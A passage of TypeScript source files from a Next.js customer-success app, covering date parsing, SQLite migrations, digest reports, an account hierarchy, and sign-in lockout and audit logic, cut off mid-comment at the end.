export type DateParse = { date: string } | { error: string; ambiguous?: boolean };

/**
 * Reads a date typed into a form or a spreadsheet as a calendar date.
 * - 2027-03-31 (optionally followed by a time, which is ignored: the date is taken as written)
 * - 31-Mar-2027, 31 March 2027, March 31, 2027, Wed Mar 31 2027 …
 * - 31/03/2027 and 03/31/2027 are clear (no month 31). 03/04/2027 could be 3 April or 4 March: it is
 *   read with the day/month order the person chose for the file, or refused as ambiguous if none.
 * Impossible dates (30 February) and two-digit years are refused.
 */
export function parseCalendarDate(input: unknown, order?: DateOrder): DateParse {
  const s = String(input ?? "").trim();
  if (!s) return { error: "empty date" };
  let m = /^(\d{4})-(\d{1,2})-(\d{1,2})(?:[T ][\d:.]+(?:Z|[+-]\d{2}:?\d{2})?)?$/.exec(s);
  if (m) {
    const v = validYmd(+m[1], +m[2], +m[3]);
    return v ? { date: v } : { error: `"${s}" is not a real date` };
  }
  m = /^(\d{1,2})[/.-](\d{1,2})[/.-](\d{2,4})$/.exec(s);
  if (m) {
    if (m[3].length !== 4) return { error: `"${s}": use a four-digit year` };
    const a = +m[1], b = +m[2], y = +m[3];
    let day: number, month: number;
    if (a > 12 && b <= 12) { day = a; month = b; }
    else if (b > 12 && a <= 12) { day = b; month = a; }
    else if (a === b) { day = a; month = b; }
    else if (order === "dmy") { day = a; month = b; }
    else if (order === "mdy") { day = b; month = a; }
    else return { error: `"${s}" is ambiguous (day/month or month/day): choose the date order in the import preview`, ambiguous: true };
    const v = validYmd(y, month, day);
    return v ? { date: v } : { error: `"${s}" is not a real date` };
  }
  // month written as a word: find month, day and four-digit year; ignore weekday, time and zone text
  const lower = s.toLowerCase().replace(/\b\d{1,2}:\d{2}(:\d{2})?\b.*$/, "").replace(/,/g, " ");
  const mi = MONTHS.findIndex((mo) => new RegExp(`\\b${mo}[a-z]*\\.?(?![a-z])`).test(lower));
  if (mi >= 0) {
    const nums = lower.match(/\b\d{1,4}(?:st|nd|rd|th)?\b/g)?.map((x) => x.replace(/\D/g, "")) ?? [];
    const year = nums.find((x) => x.length === 4);
    const day = nums.find((x) => x.length <= 2);
    if (!year) return { error: `"${s}": use a four-digit year` };
    if (!day || nums.length !== 2) return { error: `"${s}" is not a date this app can read` };
    const v = validYmd(+year, mi + 1, +day);
    return v ? { date: v } : { error: `"${s}" is not a real date` };
  }
  return { error: `"${s}" is not a date this app can read (use YYYY-MM-DD, DD/MM/YYYY or 31-Mar-2027)` };
}

/** True when a typed date only makes sense once a day/month order is chosen. */
export function isAmbiguousDate(input: unknown): boolean {
  const r = parseCalendarDate(input);
  return "ambiguous" in r && !!r.ambiguous;
}
```

### lib/db.ts

199 lines

```ts
import "server-only";
import Database from "better-sqlite3";
import fs from "node:fs";
import path from "node:path";
import bcrypt from "bcryptjs";
import crypto from "node:crypto";

const DB_PATH = process.env.RETENTIA_DB_PATH || path.join(process.cwd(), "data", "retentia.db");
/** folder holding the database; uploaded files live beside it (e.g. uploads/avatars) */
export const DATA_DIR = path.dirname(DB_PATH);

export const DEFAULT_SUPERADMIN_EMAIL = "superadmin@platform.io";

/**
 * Passwords that were once printed in the README, manuals or seed scripts. Any account still using
 * one is made to choose a new password at its next sign-in, and they can never be set again.
 */
export const PUBLISHED_PASSWORDS = [/* [redacted]: passwords printed in older documents */];

/** bump when migrate() gains steps, so a hot-reloaded dev server re-runs it on its cached handle */
const MIGRATION_VERSION = 11;

type G = typeof globalThis & { __retentiaDb?: Database.Database; __retentiaMigratedV?: number };

function init(): Database.Database {
  fs.mkdirSync(path.dirname(DB_PATH), { recursive: true });
  const db = new Database(DB_PATH);
  db.pragma("journal_mode = WAL");
  db.pragma("foreign_keys = ON");
  const schema = fs.readFileSync(path.join(process.cwd(), "lib", "schema.sql"), "utf8");
  db.exec(schema);
  migrate(db);
  db.prepare("INSERT OR IGNORE INTO platform_settings (id) VALUES (1)").run();
  const sa = db.prepare("SELECT id FROM users WHERE is_super_admin = 1 LIMIT 1").get();
  if (!sa) {
    // No built-in default: SUPERADMIN_PASSWORD from the environment, otherwise a one-time random password
    // printed once to the server log. Either way it must be replaced at the first sign-in.
    const fromEnv = process.env.SUPERADMIN_PASSWORD;
    const pw = fromEnv || "Init-" + crypto.randomBytes(9).toString("base64url") + "7!";
    db.prepare(
      "INSERT INTO users (tenant_id, email, name, password_hash, is_super_admin, must_change_password) VALUES (NULL, ?, ?, ?, 1, 1)"
    ).run(DEFAULT_SUPERADMIN_EMAIL, "Platform Super Admin", bcrypt.hashSync(pw, BCRYPT_COST));
    console.log(fromEnv
      ? `[retentia] Super Admin ${DEFAULT_SUPERADMIN_EMAIL} created with SUPERADMIN_PASSWORD; a new password is required at first sign-in.`
      : `[retentia] Super Admin ${DEFAULT_SUPERADMIN_EMAIL} created. One-time password: ${pw} (shown once; a new password is required at first sign-in).`);
  }
  return db;
}

export const BCRYPT_COST = 10;

/**
 * Accounts still on a published password are closed to anyone who read the docs: the password is
 * replaced with a random one-time password and the account must choose its own at the next sign-in.
 * The one-time passwords are written to a file beside the database (never to the log or into Git).
 * Runs once per database (recorded in app_meta); bcrypt is slow on purpose, so not on every start.
 */
function rotatePublishedPasswords(db: Database.Database) {
  if (db.prepare("SELECT 1 FROM app_meta WHERE key = 'published_password_rotation_v2'").get()) return;
  const users = db.prepare("SELECT id, email, password_hash FROM users").all() as { id: number; email: string; password_hash: string }[];
  const lines: string[] = [];
  for (const u of users) {
    if (!PUBLISHED_PASSWORDS.some((p) => bcrypt.compareSync(p, u.password_hash))) continue;
    const once = "Once-" + crypto.randomBytes(9).toString("base64url") + "7!";
    db.prepare("UPDATE users SET password_hash = ?, must_change_password = 1 WHERE id = ?").run(bcrypt.hashSync(once, BCRYPT_COST), u.id);
    db.prepare("DELETE FROM sessions WHERE user_id = ?").run(u.id);
    lines.push(`${u.email}\t${once}`);
  }
  let file = "";
  if (lines.length) {
    file = path.join(DATA_DIR, `one-time-passwords-${new Date().toISOString().replace(/[:.]/g, "-")}.txt`);
    fs.writeFileSync(file, [
      "Accounts that still used a password published in the README or manuals.",
      "Each now has the one-time password below and must choose its own at the next sign-in.",
      "Hand each one over privately, then delete this file.", "", ...lines, "",
    ].join("\n"), { mode: 0o600 });
    console.log(`[retentia] ${lines.length} account(s) used a published password; one-time replacements written to ${file}`);
  }
  db.prepare("INSERT OR REPLACE INTO app_meta (key, value) VALUES ('published_password_rotation_v2', ?)")
    .run(`${new Date().toISOString()} rotated ${lines.length}${file ? ` -> ${path.basename(file)}` : ""}`);
}

/** Additive migrations for databases created before a column existed. */
function migrate(db: Database.Database) {
  const cols = db.prepare("PRAGMA table_info(sessions)").all() as { name: string }[];
  if (!cols.some((c) => c.name === "last_activity")) {
    db.exec("ALTER TABLE sessions ADD COLUMN last_activity TEXT");
    // pre-existing long-lived sessions are dropped: everyone signs in fresh under the 10-minute policy
    db.exec("DELETE FROM sessions");
  }
  addColumns(db, "users", {
    designation: "TEXT", joining_date: "TEXT", date_of_birth: "TEXT", gender: "TEXT", country: "TEXT", avatar_url: "TEXT",
  });
  addColumns(db, "business_units", {
    parent_bu_id: "INTEGER REFERENCES business_units(id) ON DELETE SET NULL", country: "TEXT", industry_sector: "TEXT",
  });
  db.exec("CREATE INDEX IF NOT EXISTS idx_bu_parent ON business_units(parent_bu_id)");
  // customer Parent / Child account hierarchy (separate from internal business units)
  addColumns(db, "accounts", {
    parent_account_id: "INTEGER REFERENCES accounts(id) ON DELETE SET NULL", child_dimension_type: "TEXT", child_segment_label: "TEXT",
  });
  db.exec("CREATE INDEX IF NOT EXISTS idx_accounts_parent ON accounts(tenant_id, parent_account_id)");
  // security fixes (2026-12-16): forced first-sign-in password change, staged sign-in
  addColumns(db, "users", { must_change_password: "INTEGER NOT NULL DEFAULT 0" });
  addColumns(db, "sessions", { stage: "TEXT" });
  db.exec("CREATE TABLE IF NOT EXISTS app_meta (key TEXT PRIMARY KEY, value TEXT NOT NULL)");
  db.exec("CREATE TABLE IF NOT EXISTS login_attempts (key TEXT PRIMARY KEY, fails INTEGER NOT NULL, window_start TEXT NOT NULL, locked_until TEXT)");
  rotatePublishedPasswords(db);
  // data retention (OBS-0009); companies already suspended count from now, so nothing is deleted by surprise
  if (!(db.prepare("PRAGMA table_info(tenants)").all() as { name: string }[]).some((c) => c.name === "suspended_at")) {
    addColumns(db, "tenants", { retention_days: "INTEGER", suspended_at: "TEXT" });
    db.exec("UPDATE tenants SET suspended_at = datetime('now') WHERE status = 'suspended'");
  }
  // Super Admin multi-factor sign-in: once, close Super Admin sessions opened before it existed
  addColumns(db, "users", { mfa_secret: "TEXT", mfa_enabled: "INTEGER NOT NULL DEFAULT 0", mfa_last_step: "INTEGER" });
  if (!db.prepare("SELECT 1 FROM app_meta WHERE key = 'superadmin_mfa_v1'").get()) {
    db.prepare("DELETE FROM sessions WHERE user_id IN (SELECT id FROM users WHERE is_super_admin = 1)").run();
    db.prepare("INSERT INTO app_meta (key, value) VALUES ('superadmin_mfa_v1', ?)").run(new Date().toISOString());
  }
  // recommended action per rule (2026-12-17); existing rules start with none
  addColumns(db, "rules", { recommendation: "TEXT NOT NULL DEFAULT ''" });
  // metric categories (2026-12-17): once, the six starter metrics (exact names) get their category; the rest stay Other
  addColumns(db, "metrics", {
    category: "TEXT NOT NULL DEFAULT 'other' CHECK (category IN ('adoption','operational','engagement','sentiment','commercial','other'))",
  });
  if (!db.prepare("SELECT 1 FROM app_meta WHERE key = 'metric_categories_v1'").get()) {
    const set = db.prepare("UPDATE metrics SET category = ? WHERE name = ? AND category = 'other'");
    let n = 0;
    db.transaction(() => {
      for (const [name, cat] of Object.entries(STARTER_METRIC_CATEGORIES)) n += set.run(cat, name).changes;
      db.prepare("INSERT INTO app_meta (key, value) VALUES ('metric_categories_v1', ?)").run(`${new Date().toISOString()} set ${n}`);
    })();
  }
  // alert workflow (2026-12-17): rules that flag Amber/Red raise alerts unless an admin turns it off
  if (!(db.prepare("PRAGMA table_info(rules)").all() as { name: string }[]).some((c) => c.name === "raise_alert")) {
    db.transaction(() => {
      db.exec("ALTER TABLE rules ADD COLUMN raise_alert INTEGER NOT NULL DEFAULT 0");
      db.exec("UPDATE rules SET raise_alert = 1 WHERE flag != 'none'");
    })();
  }
  // score-drop rules (2026-12-17): every existing rule is a metric rule
  addColumns(db, "rules", {
    kind: "TEXT NOT NULL DEFAULT 'metric' CHECK (kind IN ('metric','score_drop'))", drop_points: "INTEGER", lookback_days: "INTEGER",
  });
  db.exec(`CREATE TABLE IF NOT EXISTS alerts (
  id INTEGER PRIMARY KEY AUTOINCREMENT,
  tenant_id INTEGER NOT NULL REFERENCES tenants(id) ON DELETE CASCADE,
  account_id INTEGER NOT NULL REFERENCES accounts(id) ON DELETE CASCADE,
  rule_id INTEGER REFERENCES rules(id) ON DELETE SET NULL,
  rule_name TEXT NOT NULL,
  kind TEXT NOT NULL DEFAULT 'rule' CHECK (kind IN ('rule','score_drop')),
  severity TEXT NOT NULL CHECK (severity IN ('red','yellow','info')),
  status TEXT NOT NULL DEFAULT 'open' CHECK (status IN ('open','acknowledged','resolved','suppressed')),
  trigger_summary TEXT NOT NULL DEFAULT '',
  recommendation TEXT NOT NULL DEFAULT '',
  category TEXT,
  opened_at TEXT NOT NULL DEFAULT (datetime('now')),
  acknowledged_at TEXT,
  acknowledged_by INTEGER REFERENCES users(id) ON DELETE SET NULL,
  resolved_at TEXT,
  resolved_by INTEGER REFERENCES users(id) ON DELETE SET NULL,
  resolution_type TEXT,
  resolution_notes TEXT,
  suppressed_at TEXT,
  suppressed_by INTEGER REFERENCES users(id) ON DELETE SET NULL,
  suppression_reason TEXT,
  suppression_notes TEXT,
  suppressed_until TEXT,
  auto_closed INTEGER NOT NULL DEFAULT 0,
  updated_at TEXT NOT NULL DEFAULT (datetime('now'))
);
CREATE INDEX IF NOT EXISTS idx_alerts_tenant_status ON alerts(tenant_id, status);
CREATE INDEX IF NOT EXISTS idx_alerts_account ON alerts(account_id);
CREATE UNIQUE INDEX IF NOT EXISTS idx_alerts_one_active ON alerts(account_id, rule_id) WHERE status IN ('open','acknowledged');`);
}

/** Category of each starter metric (new companies get them from lib/tenant-setup.ts; older ones by this migration). */
export const STARTER_METRIC_CATEGORIES: Record<string, string> = {
  "Adoption": "adoption", "Days to Renewal": "commercial", "NPS": "sentiment", "Open Escalations": "operational",
  "Customer Sentiment": "sentiment", "Executive Sponsor Engaged": "engagement",
};

/** ALTER TABLE ... ADD COLUMN for each column the table does not have yet (nullable, no default: always safe). */
function addColumns(db: Database.Database, table: string, defs: Record<string, string>) {
  const have = new Set((db.prepare(`PRAGMA table_info(${table})`).all() as { name: string }[]).map((c) => c.name));
  for (const [col, def] of Object.entries(defs)) if (!have.has(col)) db.exec(`ALTER TABLE ${table} ADD COLUMN ${col} ${def}`);
}

export function db(): Database.Database {
  const g = globalThis as G;
  if (!g.__retentiaDb) g.__retentiaDb = init();
  // a hot-reloaded dev server keeps the old handle: make sure migrations ran on it too
  if (g.__retentiaMigratedV !== MIGRATION_VERSION) { migrate(g.__retentiaDb); g.__retentiaMigratedV = MIGRATION_VERSION; }
  return g.__retentiaDb;
}

export function tx<T>(fn: () => T): T {
  return db().transaction(fn)();
}
```

### lib/digest.ts

106 lines

```ts
import "server-only";
import { db } from "./db";
import { scopedAccounts, valuesByAccount, type AccountRow } from "./queries";
import { tenantMetrics } from "./accounts";
import type { TenantCtx } from "./auth";
import type { Explain, Status } from "./types";
import { statusLabel } from "./status";
import { daysBetween, todayIn } from "./dates";
import { scopedAlerts, type AlertRow } from "./alerts";
import { SEVERITY_LABEL, ALERT_STATUS_LABEL, ageDays } from "./alert-shared";
import { categoryLabel } from "./categories";

const PERIOD_DAYS = { daily: 1, weekly: 7, monthly: 30 } as const;
const RANK: Record<Status, number> = { green: 0, yellow: 1, red: 2 };

export interface RiskItem {
  account: AccountRow; prevScore: number | null; prevStatus: Status | null; delta: number | null;
  worsened: boolean; drivers: string;
  /** recommended actions of the rules behind the risk (worst first, no repeats) */
  actions: string[];
}
export interface RenewalItem { account: AccountRow; days: number }
export interface StaleItem { account: AccountRow; metric: string; lastUpdated: string | null }

const sqlTs = (d: Date) => d.toISOString().replace("T", " ").slice(0, 19);

export function buildDigest(ctx: TenantCtx) {
  const t = ctx.tenant;
  const periodDays = PERIOD_DAYS[t.report_schedule];
  const since = new Date(Date.now() - periodDays * 864e5);
  const accounts = scopedAccounts(ctx);
  const ids = accounts.map((a) => a.id);

  // baseline score at the start of the reporting period
  const baseline = new Map<number, { score: number; status: Status }>();
  const q = db().prepare("SELECT score, status FROM score_history WHERE account_id = ? AND recorded_at <= ? ORDER BY recorded_at DESC, id DESC LIMIT 1");
  for (const id of ids) {
    const b = q.get(id, sqlTs(since)) as { score: number; status: Status } | undefined;
    if (b) baseline.set(id, b);
  }

  const recOf = new Map((db().prepare("SELECT id, recommendation FROM rules WHERE tenant_id = ?").all(t.id) as { id: number; recommendation: string }[]).map((r) => [r.id, r.recommendation]));
  const risks: RiskItem[] = [];
  for (const a of accounts) {
    const b = baseline.get(a.id) ?? null;
    const delta = b && a.score != null ? Math.round((a.score - b.score) * 10) / 10 : null;
    const worsened = !!(b && a.status && RANK[a.status] > RANK[b.status]);
    const dropped = delta != null && delta < 0;
    if (a.status === "red" || a.status === "yellow" || dropped) {
      const ex: Explain | null = a.explain_json ? JSON.parse(a.explain_json) : null;
      const worstFirst = ex ? ex.fired.slice().sort((x, y) => x.points - y.points) : [];
      const drivers = worstFirst.slice(0, 3).map((f) => `${f.name} (${f.points > 0 ? "+" : ""}${f.points})`).join("; ");
      const actions = [...new Set(worstFirst.map((f) => (recOf.get(f.ruleId) ?? f.recommendation ?? "").trim()).filter(Boolean))].slice(0, 3);
      risks.push({ account: a, prevScore: b?.score ?? null, prevStatus: b?.status ?? null, delta, worsened, drivers, actions });
    }
  }
  risks.sort((x, y) => Number(y.worsened) - Number(x.worsened) || RANK[y.account.status ?? "green"] - RANK[x.account.status ?? "green"] || (x.delta ?? 0) - (y.delta ?? 0));

  const today = todayIn(); // calendar date in India, not UTC
  const renewals: RenewalItem[] = accounts
    .filter((a) => a.renewal_date)
    .map((a) => ({ account: a, days: daysBetween(today, a.renewal_date!) }))
    .filter((r) => r.days >= 0 && r.days <= t.renewal_window_days)
    .sort((x, y) => x.days - y.days);

  const manual = tenantMetrics(t.id).filter((m) => m.editable_by === "csm");
  const vals = valuesByAccount(t.id, ids);
  const staleCut = Date.now() - t.stale_days * 864e5;
  const stale: StaleItem[] = [];
  for (const a of accounts)
    for (const m of manual) {
      const v = vals.get(a.id)?.get(m.id);
      const ts = v ? new Date(v.updated_at.replace(" ", "T") + "Z").getTime() : null;
      if (ts == null || ts < staleCut) stale.push({ account: a, metric: m.name, lastUpdated: v?.updated_at ?? null });
    }
  stale.sort((x, y) => (x.lastUpdated ?? "").localeCompare(y.lastUpdated ?? ""));

  // open + acknowledged alerts on the accounts in view (same visibility)
  const alerts: AlertRow[] = scopedAlerts(ctx, { status: "active" }, 5000);

  return { periodDays, since, schedule: t.report_schedule, accounts: accounts.length, risks, alerts, renewals, stale };
}

export function digestSheets(d: ReturnType<typeof buildDigest>) {
  return {
    "Risks & Score Drops": d.risks.map((r) => ({
      Account: r.account.name, Owner: r.account.owner_name ?? "", "Business Unit": r.account.bu_name ?? "",
      Status: statusLabel(r.account.status, ""), Score: r.account.score, "Status at period start": r.prevStatus ? statusLabel(r.prevStatus) : "n/a",
      "Score at period start": r.prevScore ?? "", "Score change": r.delta ?? "", Worsened: r.worsened ? "Yes" : "No",
      "Renewal Date": r.account.renewal_date ?? "", "Top drivers": r.drivers, "Recommended actions": r.actions.join(" | "),
    })),
    "Open Alerts": d.alerts.map((a) => ({
      Account: a.account_name, Owner: a.owner_name ?? "", "Business Unit": a.bu_name ?? "", Severity: SEVERITY_LABEL[a.severity],
      Status: ALERT_STATUS_LABEL[a.status], Alert: a.rule_name, Trigger: a.trigger_summary,
      Category: a.kind === "score_drop" ? "Score drop" : categoryLabel(a.category), "Recommended action": a.recommendation,
      Opened: a.opened_at, "Age (days)": ageDays(a.opened_at), "Acknowledged by": a.acknowledged_name ?? "",
    })),
    "Upcoming Renewals": d.renewals.map((r) => ({
      Account: r.account.name, Owner: r.account.owner_name ?? "", "Business Unit": r.account.bu_name ?? "",
      "Renewal Date": r.account.renewal_date, "Days to renewal": r.days, Status: statusLabel(r.account.status, ""), Score: r.account.score,
    })),
    "Stale Manual Fields": d.stale.map((s) => ({
      Account: s.account.name, Owner: s.account.owner_name ?? "", Field: s.metric, "Last updated": s.lastUpdated ?? "Never",
    })),
  };
}
```

### lib/hierarchy-shared.ts

23 lines

```ts
/** Shared by client and server: customer Parent / Child account hierarchy vocabulary. */

/** Suggested ways a Parent account's children are categorized; admins may type any custom category. */
export const CHILD_DIMENSIONS = ["Geography", "Region", "Business Unit", "Industry Vertical"] as const;

/** Suggested slice values per suggested dimension (Geography uses the full country list instead). */
export const SEGMENT_SUGGESTIONS: Record<string, string[]> = {
  Region: ["North", "South", "East", "West", "Central", "EMEA", "APAC", "Americas"],
  "Industry Vertical": ["Automobile", "Medical", "IT", "Banking", "Retail", "Manufacturing", "Pharma", "Logistics"],
  "Business Unit": ["Corporate", "Consumer", "Enterprise", "Services"],
};

export type HierarchyType = "parent" | "child" | "standalone";

export const HIERARCHY_TYPE_LABEL: Record<HierarchyType, string> = {
  parent: "Parent account", child: "Child account", standalone: "Standalone",
};

/** Trim, collapse inner whitespace, cap length; empty -> null. */
export function cleanLabel(v: unknown, max = 60): string | null {
  const s = String(v ?? "").replace(/\s+/g, " ").trim().slice(0, max);
  return s || null;
}
```

### lib/hierarchy.ts

92 lines

```ts
import "server-only";
import { db } from "./db";
import { tenantMetrics } from "./accounts";
import { daysUntil } from "./renewal";
import type { Metric, Status, Tenant } from "./types";

/**
 * Customer Parent / Child account hierarchy (the `accounts` table).
 * This is about the CUSTOMER's structure (a parent company and its regional / vertical subsidiaries),
 * and is deliberately separate from internal Business Units (`business_units`, our own org).
 *
 * Model: two levels. A top-level account (parent_account_id NULL) is "Standalone" until it has at
 * least one child, then it is a "Parent". A Child points at a top-level account of the same tenant.
 */

/** The account plus all of its descendants (tenant-bound, cycle-safe). */
export function accountDescendantIds(tenantId: number, accountId: number): number[] {
  return (db().prepare(
    `WITH RECURSIVE d(id) AS (
       SELECT id FROM accounts WHERE id = ? AND tenant_id = ?
       UNION SELECT a.id FROM accounts a JOIN d ON a.parent_account_id = d.id WHERE a.tenant_id = ?
     ) SELECT id FROM d`
  ).all(accountId, tenantId, tenantId) as { id: number }[]).map((r) => r.id);
}

export function childCount(tenantId: number, accountId: number): number {
  return (db().prepare("SELECT COUNT(*) n FROM accounts WHERE tenant_id = ? AND parent_account_id = ?").get(tenantId, accountId) as { n: number }).n;
}

export interface ParentRef { id: number; name: string; owner_id: number | null; parent_account_id: number | null; child_dimension_type: string | null }

/**
 * Throws a user-facing Error unless `parentId` may be the parent of `accountId` (0 / null = a new account):
 * same tenant, not itself, not one of its own descendants (no cycles), parent is top-level, and the
 * account being linked has no children of its own (hierarchy stays two levels).
 */
export function assertValidParent(tenantId: number, accountId: number | null, parentId: number | null): ParentRef | null {
  if (parentId == null) return null;
  const p = db().prepare(
    "SELECT id, name, owner_id, parent_account_id, child_dimension_type FROM accounts WHERE id = ? AND tenant_id = ?"
  ).get(parentId, tenantId) as ParentRef | undefined;
  if (!p) throw new Error("Parent account not found in this company.");
  if (accountId) {
    if (parentId === accountId) throw new Error("An account cannot be its own parent.");
    if (accountDescendantIds(tenantId, accountId).includes(parentId)) throw new Error("That would create a circular hierarchy: the chosen parent sits under this account.");
    const n = childCount(tenantId, accountId);
    if (n > 0) throw new Error(`This account is a Parent of ${n} child account(s), so it cannot become a Child. Move or unlink its children first.`);
  }
  if (p.parent_account_id != null) throw new Error(`"${p.name}" is itself a Child account. Choose a top-level / Parent account.`);
  return p;
}

const ARR_RE = /\bARR\b|annual recurring revenue/i;
/** The tenant's ARR metric: a currency metric named like ARR, else the first currency metric. */
export function arrMetric(tenantId: number, metrics: Metric[] = tenantMetrics(tenantId)): Metric | undefined {
  const cur = metrics.filter((m) => m.format === "currency");
  return cur.find((m) => ARR_RE.test(m.name)) ?? cur[0];
}

export interface FamilyMember { id: number; name: string; status: Status | null; score: number | null; renewal_date: string | null }
export interface FamilyStats {
  members: number;
  arrTotal: number; parentArr: number; childArr: number;
  counts: { green: number; yellow: number; red: number; none: number };
  /** ARR-weighted when ARR is tracked and non-zero, else a plain average of scored members */
  avgScore: number | null; overall: Status | null;
  earliest: { id: number; name: string; days: number; date: string } | null;
}

/** Roll-up across a Parent and the children passed in (callers pass only the children the viewer may see). */
export function familyStats(tenant: Pick<Tenant, "green_min" | "yellow_min">, parent: FamilyMember, children: FamilyMember[], arrOf: (id: number) => number): FamilyStats {
  const all = [parent, ...children];
  const counts = { green: 0, yellow: 0, red: 0, none: 0 };
  all.forEach((m) => counts[m.status ?? "none"]++);
  const parentArr = arrOf(parent.id);
  const childArr = children.reduce((s, c) => s + arrOf(c.id), 0);
  const scored = all.filter((m) => m.score != null);
  const wSum = scored.reduce((s, m) => s + arrOf(m.id), 0);
  const avgScore = !scored.length ? null : Math.round(
    wSum > 0 ? scored.reduce((s, m) => s + m.score! * arrOf(m.id), 0) / wSum : scored.reduce((s, m) => s + m.score!, 0) / scored.length
  );
  const overall: Status | null = avgScore == null ? null : avgScore >= tenant.green_min ? "green" : avgScore >= tenant.yellow_min ? "yellow" : "red";
  let earliest: FamilyStats["earliest"] = null;
  for (const m of all) {
    const d = daysUntil(m.renewal_date);
    if (d != null && (earliest == null || d < earliest.days)) earliest = { id: m.id, name: m.name, days: d, date: m.renewal_date! };
  }
  return { members: all.length, arrTotal: parentArr + childArr, parentArr, childArr, counts, avgScore, overall, earliest };
}

export const money = (n: number) =>
  n >= 1e9 ? `$${(n / 1e9).toFixed(1)}B` : n >= 1e6 ? `$${(n / 1e6).toFixed(1)}M` : n >= 1e3 ? `$${Math.round(n / 1e3)}K` : `$${Math.round(n)}`;
```

### lib/login-guard.ts

107 lines

```ts
import "server-only";
import { headers } from "next/headers";
import { db } from "./db";

/**
 * Sign-in protection: counts failed attempts per e-mail address and per client IP in the database
 * (so limits survive restarts and apply across processes), locks temporarily, and records every
 * attempt in the audit log with IP, browser and time.
 */
export const LOGIN_LIMITS = {
  /** failures for one e-mail address before it is locked */
  emailFails: 5,
  /** failures from one IP address (any e-mails) before that IP is blocked */
  ipFails: 20,
  /** the counting window and the lock length, in minutes */
  windowMinutes: 15,
  lockMinutes: 15,
};

export interface ClientInfo { ip: string; userAgent: string }

/**
 * Client address. The app must run behind a reverse proxy (Caddy / nginx) that appends the real
 * address to X-Forwarded-For; the last entry is the one that proxy added. Without a proxy Next.js
 * fills it from the socket. Values a client sends itself sit further left and are ignored.
 */
export async function clientInfo(): Promise<ClientInfo> {
  const h = await headers();
  const xff = (h.get("x-forwarded-for") ?? "").split(",").map((s) => s.trim()).filter(Boolean);
  const ip = (xff.at(-1) ?? h.get("x-real-ip") ?? "unknown").replace(/^::ffff:/, "").slice(0, 64);
  return { ip, userAgent: (h.get("user-agent") ?? "").slice(0, 200) };
}

interface Row { key: string; fails: number; window_start: string; locked_until: string | null }

const now = () => Date.now();
const iso = (ms: number) => new Date(ms).toISOString();

function row(key: string): Row | undefined {
  return db().prepare("SELECT * FROM login_attempts WHERE key = ?").get(key) as Row | undefined;
}

/** Minutes left on a lock for this e-mail or IP, or 0 when sign-in may be attempted. */
export function lockedMinutes(email: string, ip: string): number {
  let until = 0;
  for (const k of [`email:${email}`, `ip:${ip}`]) {
    const r = row(k);
    if (r?.locked_until) until = Math.max(until, Date.parse(r.locked_until));
  }
  return until > now() ? Math.ceil((until - now()) / 60000) : 0;
}

/** Counts one failure; returns true when this failure triggered a new lock. */
export function recordFailure(email: string, ip: string): boolean {
  let locked = false;
  for (const [k, max] of [[`email:${email}`, LOGIN_LIMITS.emailFails], [`ip:${ip}`, LOGIN_LIMITS.ipFails]] as const) {
    const r = row(k);
    const t = now();
    const fresh = !r || t - Date.parse(r.window_start) > LOGIN_LIMITS.windowMinutes * 60000;
    const fails = fresh ? 1 : r!.fails + 1;
    const lockUntil = fails >= max ? iso(t + LOGIN_LIMITS.lockMinutes * 60000) : null;
    if (lockUntil && !(r?.locked_until && Date.parse(r.locked_until) > t)) locked = true;
    db().prepare(
      `INSERT INTO login_attempts (key, fails, window_start, locked_until) VALUES (?, ?, ?, ?)
       ON CONFLICT(key) DO UPDATE SET fails = excluded.fails, window_start = excluded.window_start,
         locked_until = COALESCE(excluded.locked_until, login_attempts.locked_until)`
    ).run(k, fails, fresh ? iso(t) : r!.window_start, lockUntil);
  }
  return locked;
}

/** A correct password clears the e-mail's counter (the IP counter keeps running for its window). */
/** OBS-0413: when this email's sign-in lock ends (ISO), or null if it is not locked. */
export function lockedUntil(email: string): string | null {
  const r = row(`email:${email.toLowerCase()}`);
  return r?.locked_until && Date.parse(r.locked_until) > now() ? r.locked_until : null;
}

/** "2:32 PM" in India time, for "Locked until …" labels. */
export const lockTime = (iso: string) =>
  new Intl.DateTimeFormat("en-IN", { timeZone: "Asia/Kolkata", hour: "numeric", minute: "2-digit", hour12: true }).format(new Date(iso)).toUpperCase();

/** OBS-0413: an admin password reset lifts the person's sign-in lock at once. Returns true if one was lifted. */
export function clearSignInLock(email: string): boolean {
  const r = db().prepare("DELETE FROM login_attempts WHERE key = ? AND locked_until IS NOT NULL").run(`email:${email.toLowerCase()}`);
  db().prepare("DELETE FROM login_attempts WHERE key = ?").run(`email:${email.toLowerCase()}`);
  return r.changes > 0;
}

export function recordSuccess(email: string) {
  db().prepare("DELETE FROM login_attempts WHERE key = ?").run(`email:${email}`);
}

/** Sign-in entries for the audit log: tenant users in their company log, everyone else in the platform log. */
export function auditLogin(
  action: "auth.login.success" | "auth.login.failure" | "auth.login.locked" | "auth.mfa.failure" | "auth.mfa.success" | "auth.mfa.enrolled",
  info: ClientInfo,
  email: string,
  user: { id: number; tenant_id: number | null } | undefined,
  reason?: string,
) {
  const tenantId = user?.tenant_id ?? null;
  db().prepare(
    `INSERT INTO audit_log (scope, tenant_id, actor_id, actor_email, action, details) VALUES (?, ?, ?, ?, ?, ?)`
  ).run(tenantId ? "company" : "platform", tenantId, user?.id ?? null, email.slice(0, 200), action,
    JSON.stringify({ ip: info.ip, browser: info.userAgent, ...(reason ? { reason } : {}) }));
}
```

### lib/metric-utils.ts

189 lines

```ts
// Shared (client + server) helpers for dynamic metrics.
import type { Comparator, ConditionNode, Metric, MetricFormat } from "./types";

export const FORMAT_LABEL: Record<MetricFormat, string> = {
  percent: "Percentage (%)",
  number: "Number (#)",
  currency: "Currency ($)",
  picklist: "Picklist / Dropdown",
  boolean: "Boolean (Yes/No)",
};

export function isNumericFormat(f: MetricFormat) {
  return f === "percent" || f === "number" || f === "currency";
}

export function metricOptions(m: Pick<Metric, "options_json">): string[] {
  try {
    const v = JSON.parse(m.options_json);
    return Array.isArray(v) ? v.map(String) : [];
  } catch {
    return [];
  }
}

export function comparatorsFor(f: MetricFormat): Comparator[] {
  if (isNumericFormat(f)) return ["<", "<=", ">", ">=", "==", "!=", "between"];
  return ["==", "!="];
}

export type StoredValue = { value_num: number | null; value_text: string | null };

/** Sensible ranges: a percentage is 0-100, money is never negative, any number stays below a trillion. */
export const NUMBER_LIMITS = { percent: [0, 100], currency: [0, 1e12], number: [-1e12, 1e12] } as const;

/**
 * A number typed as text. Commas are accepted only as thousands separators, in the international
 * (1,200,000) or Indian (12,00,000) style; a currency symbol, spaces and a trailing % are ignored.
 * Anything else that could be misread is refused instead of guessed: 1.200,50 (European decimal
